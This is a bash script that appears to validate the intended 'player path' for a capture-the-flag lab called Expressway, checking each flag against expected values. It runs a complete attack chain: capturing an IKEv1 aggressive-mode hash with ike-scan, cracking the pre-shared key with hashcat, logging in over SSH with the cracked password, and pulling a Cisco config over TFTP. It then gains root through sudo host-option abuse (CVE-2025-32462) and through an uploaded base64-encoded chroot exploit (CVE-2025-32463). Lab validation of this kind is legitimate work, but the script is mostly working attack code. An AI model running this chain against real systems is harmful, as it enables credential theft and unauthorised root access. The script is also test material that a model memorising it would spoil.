#!/usr/bin/env bash
set -Eeuo pipefail

TARGET="${TARGET_HOST:-expressway-target}"
EXPECTED_PSK="${EXPECTED_IKE_PSK:?EXPECTED_IKE_PSK is required}"
EXPECTED_USER="${EXPECTED_USER_FLAG:?EXPECTED_USER_FLAG is required}"
EXPECTED_ROOT="${EXPECTED_ROOT_FLAG:?EXPECTED_ROOT_FLAG is required}"
WORK="$(mktemp -d /tmp/expressway-player.XXXXXX)"
SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=5 -o ServerAliveInterval=5 -o ServerAliveCountMax=1 -o LogLevel=ERROR)

remote() {
    sshpass -p "$CRACKED" ssh "${SSH_OPTS[@]}" "ike@$TARGET" "$1"
}

echo "[1/7] Capture the real IKEv1 Aggressive Mode exchange"
ike-scan -A --retry=2 --timeout=2000 --pskcrack="$WORK/ike.hash" "$TARGET" | tee "$WORK/ike-scan.txt"
grep -Fq 'ID(Type=ID_USER_FQDN, Value=ike@expressway.trytopwn.test)' "$WORK/ike-scan.txt"
grep -Fq '(XAUTH)' "$WORK/ike-scan.txt"
grep -Fq '(Dead Peer Detection v1.0)' "$WORK/ike-scan.txt"
test -s "$WORK/ike.hash"

echo "[2/7] Recover the PSK offline with Hashcat"
hashcat -m 5400 -a 0 "$WORK/ike.hash" /tests/wordlist.txt --force --quiet >/dev/null 2>&1
CRACKED="$(hashcat --show -m 5400 "$WORK/ike.hash" /tests/wordlist.txt --quiet 2>/dev/null | awk -F: 'NF > 1 {print $NF; exit}')"
test "$CRACKED" = "$EXPECTED_PSK"

echo "[3/7] Verify credential reuse and retrieve the User Flag"
REMOTE_UID="$(remote 'id -u')"
test "$REMOTE_UID" = "1001"
USER_VALUE="$(remote 'cat /home/ike/user.txt')"
test "$USER_VALUE" = "$EXPECTED_USER"

echo "[4/7] Retrieve the real Cisco configuration over TFTP"
tftp "$TARGET" -c get ciscortr.cfg
grep -Fq 'crypto isakmp policy 1' ciscortr.cfg
grep -Fq 'hostname expressway' ciscortr.cfg
grep -Fq 'domain expressway.trytopwn.test' ciscortr.cfg

echo "[5/7] Discover the host alias from the inactive Squid access log"
HOSTNAME_CLUE="$(remote "grep -o 'offramp\.expressway\.trytopwn\.test' /var/log/squid/access.log.1 | head -n 1")"
test "$HOSTNAME_CLUE" = "offramp.expressway.trytopwn.test"

echo "[6/7] Diagnose and verify CVE-2025-32462 host-option behavior"
for sudo_bin in /usr/bin/sudo /usr/local/bin/sudo; do
    echo "--- $sudo_bin version ---"
    remote "$sudo_bin -V | sed -n '1,8p'" 2>&1 || true
    echo "--- $sudo_bin policy on discovered host ---"
    remote "$sudo_bin -n -l -h $HOSTNAME_CLUE" 2>&1 || true
    echo "--- $sudo_bin command: -h host -n id ---"
    remote "$sudo_bin -h $HOSTNAME_CLUE -n /usr/bin/id -u" 2>&1 || true
    echo "--- $sudo_bin command: -n -h host id ---"
    remote "$sudo_bin -n -h $HOSTNAME_CLUE /usr/bin/id -u" 2>&1 || true
    echo "--- $sudo_bin command: -h host id ---"
    remote "$sudo_bin -h $HOSTNAME_CLUE /usr/bin/id -u" 2>&1 || true
done
echo "--- hostname resolution ---"
remote "getent hosts $HOSTNAME_CLUE || true" 2>&1 || true

LOCAL_POLICY="$(remote '/usr/bin/sudo -n -l' 2>&1 || true)"
REMOTE_POLICY="$(remote "/usr/bin/sudo -n -l -h $HOSTNAME_CLUE" 2>&1)"
printf '%s\n' "Local sudo policy: $LOCAL_POLICY" "Offramp sudo policy: $REMOTE_POLICY"
printf '%s\n' "$REMOTE_POLICY" | grep -Fq 'NOPASSWD: ALL'

if remote '/usr/bin/sudo -n /usr/bin/id -u' >/dev/null 2>&1; then
    echo "Unexpected: sudo without a host override succeeded"
    exit 1
fi

sudo_host_command() {
    local sudo_bin="$1"
    local command="$2"
    remote "$sudo_bin -h $HOSTNAME_CLUE -n $command"
}

set +e
HOST_ROOT_OUTPUT="$(sudo_host_command /usr/bin/sudo "/bin/sh -c 'id -u; cat /root/root.txt'" 2>&1)"
HOST_ROOT_STATUS=$?
set -e
printf '%s\n' "sudo 1.9.13p3 host-option exit=$HOST_ROOT_STATUS"
if [ "$HOST_ROOT_STATUS" != "0" ] || ! printf '%s\n' "$HOST_ROOT_OUTPUT" | tr -d '\r' | grep -Fxq '0'; then
    printf '%s\n' "$HOST_ROOT_OUTPUT" | tail -n 20
    echo "sudo 1.9.13p3 host-option command did not execute as root"
    exit 1
fi
if ! printf '%s\n' "$HOST_ROOT_OUTPUT" | tr -d '\r' | grep -Fxq "$EXPECTED_ROOT"; then
    printf '%s\n' "$HOST_ROOT_OUTPUT" | tail -n 20
    echo "sudo 1.9.13p3 host-option command could not read the Root Flag"
    exit 1
fi

set +e
LOCAL_HOST_ROOT_OUTPUT="$(sudo_host_command /usr/local/bin/sudo "/bin/sh -c 'id -u; cat /root/root.txt'" 2>&1)"
LOCAL_HOST_ROOT_STATUS=$?
set -e
printf '%s\n' "sudo 1.9.17 host-option exit=$LOCAL_HOST_ROOT_STATUS"
if [ "$LOCAL_HOST_ROOT_STATUS" != "0" ] || ! printf '%s\n' "$LOCAL_HOST_ROOT_OUTPUT" | tr -d '\r' | grep -Fxq '0'; then
    printf '%s\n' "$LOCAL_HOST_ROOT_OUTPUT" | tail -n 20
    echo "sudo 1.9.17 host-option command did not execute as root"
    exit 1
fi
if ! printf '%s\n' "$LOCAL_HOST_ROOT_OUTPUT" | tr -d '\r' | grep -Fxq "$EXPECTED_ROOT"; then
    printf '%s\n' "$LOCAL_HOST_ROOT_OUTPUT" | tail -n 20
    echo "sudo 1.9.17 host-option command could not read the Root Flag"
    exit 1
fi

echo "[7/7] Verify CVE-2025-32463 with sudo 1.9.17; 1.9.13p3 must remain unaffected"
base64 -w0 /tests/chroot-exploit.sh > "$WORK/chroot-exploit.b64"
CHROOT_PAYLOAD="$(cat "$WORK/chroot-exploit.b64")"
remote "printf '%s' '$CHROOT_PAYLOAD' | base64 -d > /tmp/expressway-chroot-exploit.sh && chmod 0755 /tmp/expressway-chroot-exploit.sh && /bin/bash /tmp/expressway-chroot-exploit.sh" >"$WORK/chroot-result.txt" 2>&1
CHROOT_ROOT="$(remote 'cat /tmp/expressway-root-proof')"
test "$CHROOT_ROOT" = "$EXPECTED_ROOT"

echo "Expressway player-path validation: PASS"
